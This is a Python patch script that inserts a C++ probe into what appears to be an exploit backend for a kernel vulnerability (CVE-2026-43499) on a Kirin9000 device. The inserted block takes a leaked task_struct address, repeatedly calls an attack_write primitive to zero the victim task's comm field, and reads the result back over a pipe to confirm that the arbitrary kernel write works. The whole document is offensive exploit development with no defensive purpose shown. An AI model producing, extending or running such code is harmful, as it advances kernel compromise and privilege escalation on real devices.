#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Add GLK_TASK_PROBE: leaf-zero the victim's task_struct->comm and read its
length back through the 'M' pipe command.  comm_len 0/8 proves both that the
perf-leaked child_task really is the victim and that a task-relative write can
land; comm_len 15 means either the address is wrong or the write missed."""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '        if (std::getenv("GLK_L5") != nullptr) {'
assert ANCHOR in s

BLOCK = '''        /* GLK_TASK_PROBE: the cheap way to answer "is child_task the victim?".
         * The victim sets PR_SET_NAME, so zeroing task_struct->comm is visible
         * from userspace as a shorter /proc/self/comm -- the same signal the W3
         * leaf-direction probe uses.  comm_len 0 or 8 means the store landed on
         * the victim (address right, task-relative write works); 15 means the
         * 8-byte zero went elsewhere -- either the perf-leaked address is not
         * this task, or the route missed. */
        if (std::getenv("GLK_TASK_PROBE") != nullptr) {
            support::run_state::enter("w2p");
            const uintptr_t comm_target =
                    child_task + ghostlock::profile::task_comm_off();
            char tbuf[24];
            char pbuf[24];
            (void) snprintf(tbuf, sizeof(tbuf), "%zx", static_cast<size_t>(0));
            (void) snprintf(pbuf, sizeof(pbuf), "%zx",
                            (comm_target - 8) | static_cast<uintptr_t>(1));
            (void) setenv("GLK_ARM_CHILD", "1", 1);
            (void) setenv("GLK_TARGET_RAW", tbuf, 1);
            (void) setenv("GLK_PARENT_RAW", pbuf, 1);
            const memory::WriteRequest probe = memory::WriteRequest::make(
                comm_target, memory::WriteMode::Zero, 1);
            for (uint32_t attempt = 1; attempt <= 8; attempt++) {
                pr_info("PROBE comm target=0x%016zx pc=0x%s attempt %u/8\\n",
                        comm_target, pbuf, attempt);
                (void) Cve2026_43499Policy::template attack_write<M>(
                    session, probe, "PROBE: comm leaf zero");
                support::discard_prebuilt_page();
            }
            (void) unsetenv("GLK_ARM_CHILD");
            (void) unsetenv("GLK_TARGET_RAW");
            (void) unsetenv("GLK_PARENT_RAW");
            if (write(pipes.cmd_write.get(), "M", 1) == 1) {
                uint32_t report = 0;
                if (read(pipes.uid_read.get(), &report, sizeof(report)) ==
                    static_cast<ssize_t>(sizeof(report))) {
                    const uint32_t len = (report >> 8) & 0xff;
                    pr_info("PROBE comm_len=%u comm[0]=%02x => %s\\n",
                            len, report & 0xff,
                            len == 15 ? "task address or route is wrong"
                                      : "child_task is the victim, write landed");
                } else {
                    pr_warning("PROBE: victim did not answer the M command\\n");
                }
            }
            support::run_state::complete("w2p");
        }

'''

s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('task probe added')
